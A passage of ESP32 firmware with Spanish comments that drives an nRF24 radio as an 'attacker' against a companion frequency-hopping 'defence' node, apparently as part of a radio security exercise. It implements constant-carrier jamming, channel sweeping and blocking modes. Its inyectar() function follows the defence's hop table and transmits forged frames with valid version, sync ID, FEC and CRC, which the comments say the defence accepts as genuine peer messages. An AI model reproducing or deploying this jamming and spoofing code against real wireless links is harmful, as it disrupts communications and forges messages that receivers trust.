    for (uint8_t i = 0; i < n; i++) Serial.printf(" %u", canalesEsp[i]);
    Serial.println();
  }
}

static void revisar_selector() {
  static char cfgTipo = 0;  // 0 = comandos de un char; 'C'/'L' = leyendo config
  static String cfgBuf;
  while (Serial.available() > 0) {
    char c = (char)Serial.read();
    if (cfgTipo) {
      if (c == '\n' || c == '\r') {
        aplicar_config(cfgTipo, cfgBuf);
        cfgTipo = 0;
        cfgBuf = "";
      } else if ((c >= '0' && c <= '9') || c == ',' || (cfgTipo == 'T' && c >= 32 && c < 127)) {
        cfgBuf += c;
      }
      continue;
    }
    if (c == 'C' || c == 'L' || c == 'D' || c == 'T' || c == 'A') {
      cfgTipo = c;
      cfgBuf = "";
    } else if (c == '1') fijar_modo(M_PORTADORA);
    else if (c == '2') fijar_modo(M_CONEJO);
    else if (c == '3') fijar_modo(M_CANALES);
    else if (c == '4') fijar_modo(M_BLOQUEO);
    else if (c == '0') fijar_modo(M_APAGADO);
    else if (c == '5') fijar_modo(M_PERSIGUE);
    else if (c == '6') fijar_modo(M_DIBUJO);
    else if (c == '7') fijar_modo(M_SECUESTRO);
    else if (c == 'b' || c == 'B') fijar_modo(M_PORTADORA);
  }
  bool b1 = digitalRead(PIN_B1) == LOW;
  static unsigned long ultimoB1 = 0;
  if (b1 && !b1Previo && millis() - ultimoB1 > 250) {
    ultimoB1 = millis();
    fijar_modo((Modo)((modo + 1) % 8));
  }
  b1Previo = b1;
}

static void inyectar() {
  static unsigned long ultimo = 0;
  if (millis() - ultimo < 20) return;
  ultimo = millis();
  // Sigue la tabla de salto de la defensa (un paso cada 250 ms) y de
  // paso visita el canal 76 fijo, donde la defensa arranca sin saltar.
  static uint8_t ultimoIdx = 255;
  uint8_t idx = (millis() / 250) % (hop_count + 1);
  uint8_t canal = idx == hop_count ? 76 : hop_table[idx];
  if (idx != ultimoIdx) {
    ultimoIdx = idx;
    radio.setChannel(canal);
    ataqueCanalActual = canal;
  }
  // Suplantacion: trama 'M' valida (version/SYNC_ID/FEC/CRC) con el texto
  // "conejo"; la defensa la acepta y entrega como mensaje del par.
  static uint8_t seq = 0;
  uint8_t payload[FEC_IN] = {0};
  payload[0] = textoSuplantLen;
  memcpy(&payload[1], textoSuplant, textoSuplantLen);
  uint8_t frame[FRAME_SIZE] = {0};
  frame[0] = PROTOCOL_VERSION;
  frame[1] = seq++;
  frame[2] = SYNC_ID;
  frame[3] = 'M';
  frame[4] = FEC_OUT;
  fec_encode(payload, FEC_IN, &frame[5]);
  frame[26] = crc8(&frame[5], FEC_OUT);
  radio.writeFast(frame, FRAME_SIZE);
  bool ok = radio.txStandBy(250);
  display_bits(0b10110110);  // S = suplantacion (a c d f g)
  Serial.printf("[SUPLANT] inyecta en canal %u: %s\n", canal,
                ok ? "transmitido" : "fallo TX/timeout");
}

void setup() {
  Serial.begin(115200);
  delay(300);
  pinMode(PIN_MODO, INPUT_PULLUP);
  display_init();
  display_bits(0b11111111);  // autotest: todos los segmentos 1,5 s
  delay(1500);
  display_bits(0);
  build_hop_table();
  pinMode(PIN_B1, INPUT_PULLUP);
  // Arranca bloqueando (portadora en 76): el conejo solo si se pide con 2
  // o con el boton B1, nunca como mecanismo de bloqueo.
  modo = M_BLOQUEO;
  // Con pull-up interna: 1 = MISO libre (flotante), 0 = pegada a GND
  pinMode(13, INPUT_PULLUP);
  delay(2);
  Serial.printf("MISO en reposo: %d (1 = libre, 0 = a GND)\n", digitalRead(13));
  // RGB del devkit (WS2812 en 48 o 38): en bajo se queda apagado
  pinMode(48, OUTPUT); digitalWrite(48, LOW);
  pinMode(38, OUTPUT); digitalWrite(38, LOW);
  SPI.begin(12, 13, 21, 40);             // pines propios: 10 y 11 los usa el display
  delay(100);                           // el modulo necesita asentarse tras encender
  if (!radio.begin()) {
    Serial.println("nRF24 no responde: revisa SPI, CE y CSN");
    display_bits(0b10011110);  // E = nRF no responde
    // Lectura cruda del registro STATUS: distingue cable de modulo muerto
    SPI.beginTransaction(SPISettings(1000000, MSBFIRST, SPI_MODE0));
    pinMode(PIN_CSN, OUTPUT);
    auto leer = [](uint8_t reg) {          // una transaccion por registro
      digitalWrite(PIN_CSN, LOW);
      SPI.transfer(reg & 0x1F);
      uint8_t v = SPI.transfer(0xFF);
      digitalWrite(PIN_CSN, HIGH);
      return v;
    };
    uint8_t st = leer(0x07), cfg = leer(0x00), rf = leer(0x06);
    SPI.endTransaction();
    Serial.printf("registros: STATUS=0x%02X CONFIG=0x%02X RF=0x%02X\n", st, cfg, rf);
    Serial.println("un nRF sano da STATUS=0x0E CONFIG=0x08 RF=0x0E");
    return;
  }
  // El reset no limpia RF_SETUP: si quedaron CONT_WAVE/PLL_LOCK de un modo
  // portadora previo, el TX normal falla. stopConstCarrier() los borra.
  radio.stopConstCarrier();
  radio.powerUp();  // stopConstCarrier hace powerDown: reactivar antes de TX
  radio.setAutoAck(false);
  radio.setDataRate(RF24_250KBPS);  // ritmo de la defensa (trx_node current_dr)
  radio.setPALevel(RF24_PA_MAX);   // el modulo pelado consume poco: 20 uF bastan
  radio.openWritingPipe(PIPE);
  radio.stopListening();
  SPI.beginTransaction(SPISettings(1000000, MSBFIRST, SPI_MODE0));
  pinMode(PIN_CSN, OUTPUT);
  auto leerReg = [](uint8_t reg) -> uint8_t {
    digitalWrite(PIN_CSN, LOW);
    SPI.transfer(reg & 0x7F);
    uint8_t v = SPI.transfer(0xFF);
    digitalWrite(PIN_CSN, HIGH);
    return v;
  };
  Serial.printf("regs STATUS=0x%02X CONFIG=0x%02X RF=0x%02X CH=%02X FIFO=0x%02X\n",
                leerReg(0x07), leerReg(0x00), leerReg(0x06), leerReg(0x05), leerReg(0x17));
  SPI.endTransaction();
  Serial.println("atacante listo: 1=barrido 2=suplantacion 3=multi 4=bloqueo+escucha (o boton B1)");
}

void loop() {
  revisar_selector();
  if (modo == M_PORTADORA) {
    if (detector_rebanada()) { estabaPortadora = true; return; }
    if (detRecienSalido) { detRecienSalido = false; canalActual = 255; }
    portadora();
    estabaPortadora = true;
    return;
  }
  if (modo == M_CANALES) {
    if (detector_rebanada()) { estabaPortadora = true; return; }
    if (detRecienSalido) {
      detRecienSalido = false;
      radio.startConstCarrier(RF24_PA_MAX, canalActual == 255 ? 1 : canalActual);
    }
    canales_especificos();
    estabaPortadora = true;  // hay portadora activa: hay que rearmar al salir
    return;
  }
  if (modo == M_APAGADO) {
    static bool apagada = false;
    if (!apagada) {
      apagada = true;
      radio.stopConstCarrier();
      radio.powerUp();
      radio.setCRCLength(RF24_CRC_16);
      radio.setAutoAck(false);
      radio.setDataRate(RF24_250KBPS);
      radio.openReadingPipe(1, PIPE);
      radio.stopListening();
      display_bits(0);
      Serial.println("[APAGADO] solo escucha (sin portadora)");
    }
    detContinua = true;  // parado: escaneo continuo a maxima frecuencia (sin ataque)
    detector_rebanada();
    estabaPortadora = true;  // al salir, el rearme prepara TX
    return;
  }
  static bool apagada = false;
  if (apagada) {
    apagada = false;
    radio.powerUp();
  }
  if (modo == M_BLOQUEO) {
    bloqueo_escucha();
    return;
  }
  if (modo == M_PERSIGUE) {
    perseguir();
    return;
  }
  if (modo == M_DIBUJO) {
    dibujar_conejo();
    static bool mostrado = false;
    if (!mostrado) {  // el mapa ASCII una sola vez para verificar el patron
      mostrado = true;
        for (uint8_t f = 0; f < 60; f++) {
        Serial.println(CONEJO_IMG[f]);
      }
      Serial.println("[DIBUJO] conejo pintado en canales 0-99, 8 ms por pixel");
    }
    delay(1000);
    return;
  }
  if (modo == M_SECUESTRO) {
    secuestro();
    return;
  }
  if (estabaPortadora) {                  // saliendo de un modo con portadora
    radio.stopConstCarrier();
    radio.powerUp();
    radio.setCRCLength(RF24_CRC_16);
    radio.setAutoAck(false);
    radio.setDataRate(RF24_250KBPS);
    radio.setPALevel(RF24_PA_MAX);
    radio.openWritingPipe(PIPE);
    radio.stopListening();
    estabaPortadora = false;
    canalActual = 255;
    Serial.println("radio rearmada");
  }
  if (detector_rebanada()) return;
  if (detRecienSalido) detRecienSalido = false;  // stopListening ya dejo la radio en TX
  inyectar();
}
